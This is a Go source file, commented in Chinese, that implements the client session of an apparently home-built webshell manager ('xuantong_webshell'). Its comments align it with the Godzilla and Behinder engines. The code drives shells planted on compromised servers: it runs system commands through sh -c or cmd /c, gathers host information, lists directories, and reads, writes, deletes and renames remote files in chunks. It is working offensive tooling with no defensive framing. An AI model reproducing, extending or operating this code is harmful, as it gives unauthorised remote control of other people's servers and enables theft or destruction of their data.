package xt

import (
	"context"
	"fmt"
	"os"
	"strconv"
	"strings"
	"sync"
	"unicode/utf8"

	"golang.org/x/text/encoding/simplifiedchinese"
	"golang.org/x/text/transform"

	"xuantong/webshelllistener/engines"
)

// session 是 xuantong_webshell 的会话实现。
type session struct {
	c        *Client
	lang     string
	block    int
	encoding string
	mu       sync.Mutex
}

// call 执行一次线上调用（同一会话串行）。
func (s *session) call(ctx context.Context, op string, args ...[]byte) ([]byte, error) {
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.c.Do(ctx, op, args...)
}

// decodeText 把目标返回的字节还原成文本。
//
// 显式 encoding 优先；否则先按 UTF-8 严格校验，不合法再看成 GBK（中文 Windows
// 的 C#/ASP 马默认按系统代码页输出）。与哥斯拉引擎的自动探测策略一致。
func (s *session) decodeText(b []byte) string {
	enc := strings.TrimSpace(s.encoding)
	if enc != "" && !strings.EqualFold(enc, "auto") {
		switch strings.ToUpper(strings.ReplaceAll(enc, "-", "")) {
		case "UTF8":
			return strings.ToValidUTF8(string(b), "\uFFFD")
		case "GBK", "GB2312", "GB18030":
			if out, _, err := transform.Bytes(simplifiedchinese.GBK.NewDecoder(), b); err == nil {
				return string(out)
			}
		}
	}
	if utf8.Valid(b) {
		return string(b)
	}
	if out, _, err := transform.Bytes(simplifiedchinese.GBK.NewDecoder(), b); err == nil {
		return string(out)
	}
	return strings.ToValidUTF8(string(b), "\uFFFD")
}

// ---------------------------------------------------------------- Session

// Exec 执行系统命令（Linux 走 sh -c，Windows 走 cmd /c，由载荷决定）。
func (s *session) Exec(ctx context.Context, cmd string) (string, error) {
	out, err := s.call(ctx, "exec", []byte(cmd))
	if err != nil {
		return "", err
	}
	return s.decodeText(out), nil
}

// Info 返回基础信息（键与哥斯拉/冰蝎引擎一致，bridge 的 probe 不需要改）。
func (s *session) Info(ctx context.Context) (map[string]string, error) {
	raw, err := s.call(ctx, "info")
	if err != nil {
		return nil, err
	}
	out := map[string]string{}
	for _, ln := range strings.Split(string(raw), "\n") {
		ln = strings.TrimSuffix(strings.TrimSuffix(ln, "\n"), "\r")
		k, v, ok := strings.Cut(ln, "=")
		if !ok {
			continue
		}
		k = strings.TrimSpace(k)
		if k == "" {
			continue
		}
		out[k] = s.decodeText([]byte(v))
	}
	return out, nil
}

// ListDir 列目录。载荷回的是 `type\tperm\tsize\tmtime\tname` 行。
func (s *session) ListDir(ctx context.Context, path string) ([]engines.Entry, error) {
	raw, err := s.call(ctx, "ls", []byte(path))
	if err != nil {
		return nil, err
	}
	var out []engines.Entry
	for _, ln := range strings.Split(string(raw), "\n") {
		ln = strings.TrimSuffix(ln, "\r")
		if strings.TrimSpace(ln) == "" {
			continue
		}
		f := strings.SplitN(ln, "\t", 5)
		if len(f) < 5 {
			continue
		}
		size, _ := strconv.ParseInt(strings.TrimSpace(f[2]), 10, 64)
		out = append(out, engines.Entry{
			Name:  s.decodeText([]byte(f[4])),
			IsDir: strings.TrimSpace(f[0]) == "d",
			Size:  size,
			Time:  strings.TrimSpace(f[3]),
			Perm:  strings.TrimSpace(f[1]),
		})
	}
	return out, nil
}

// ReadFile 读整个文件（按分片推进）。
func (s *session) ReadFile(ctx context.Context, path string) ([]byte, error) {
	size, err := s.FileSize(ctx, path)
	if err != nil {
		return nil, err
	}
	if size == 0 {
		return []byte{}, nil
	}
	out := make([]byte, 0, size)
	for off := int64(0); off < size; {
		chunk, err := s.ReadChunk(ctx, path, off, s.block)
		if err != nil {
			return nil, err
		}
		if len(chunk) == 0 {
			break
		}
		out = append(out, chunk...)
		off += int64(len(chunk))
	}
	return out, nil
}

// WriteFile 覆盖写整个文件（按分片推进）。
func (s *session) WriteFile(ctx context.Context, path string, data []byte) error {
	if err := s.PrepareUpload(ctx, path); err != nil {
		return err
	}
	if len(data) == 0 {
		return s.WriteChunk(ctx, path, 0, nil)
	}
	for off := 0; off < len(data); off += s.block {
		end := off + s.block
		if end > len(data) {
			end = len(data)
		}
		if err := s.WriteChunk(ctx, path, int64(off), data[off:end]); err != nil {
			return err
		}
	}
	return nil
}

// Delete 删除文件或空目录。
func (s *session) Delete(ctx context.Context, path string) error {
	_, err := s.call(ctx, "del", []byte(path))
	return err
}

// Close 释放会话（xt 是无状态协议，客户端丢弃即可）。
func (s *session) Close() error { return nil }

// ---------------------------------------------------------------- 文件操作面

// Mkdir 建目录（对应 master 的 0xB1）。
func (s *session) Mkdir(ctx context.Context, path string) error {
	_, err := s.call(ctx, "mkdir", []byte(path))
	return err
}

// Rename 移动/重命名（对应 master 的 0xB0）。
func (s *session) Rename(ctx context.Context, from, to string) error {
	_, err := s.call(ctx, "mv", []byte(from), []byte(to))
	return err
}

// ---------------------------------------------------------------- 分片文件面

// FileSize 取远端文件字节数（不存在报错）。
func (s *session) FileSize(ctx context.Context, path string) (int64, error) {
	raw, err := s.call(ctx, "size", []byte(path))
	if err != nil {
		return -1, err
	}
	var n int64
	if _, err := fmt.Sscanf(strings.TrimSpace(string(raw)), "%d", &n); err != nil {
		return -1, fmt.Errorf("无法解析文件大小：%q", strings.TrimSpace(string(raw)))
	}
	return n, nil
}

// ReadChunk 从 off 处读取至多 n 字节。
func (s *session) ReadChunk(ctx context.Context, path string, off int64, n int) ([]byte, error) {
	return s.call(ctx, "read", []byte(path), []byte(strconv.FormatInt(off, 10)), []byte(strconv.Itoa(n)))
}

// WriteChunk 把 data 写到 off 处（off==0 表示覆盖/新建）。
func (s *session) WriteChunk(ctx context.Context, path string, off int64, data []byte) error {
	_, err := s.call(ctx, "write", []byte(path), []byte(strconv.FormatInt(off, 10)), data)
	return err
}

// PrepareUpload 让目标文件进入可接着写的状态。
//
// xt 的 write op 在 off==0 时截断/新建，后续偏移按位置写，因此不需要额外准备。
func (s *session) PrepareUpload(ctx context.Context, path string) error {
	if err := ctx.Err(); err != nil {
		return err
	}
	return nil
}

// ChunkLimit 单次写入的建议上限。
func (s *session) ChunkLimit() int { return s.block }

// debugEnabled 在 XT_DEBUG=1 时打印明文（排障用）。
func debugEnabled() bool { return os.Getenv("XT_DEBUG") != "" }
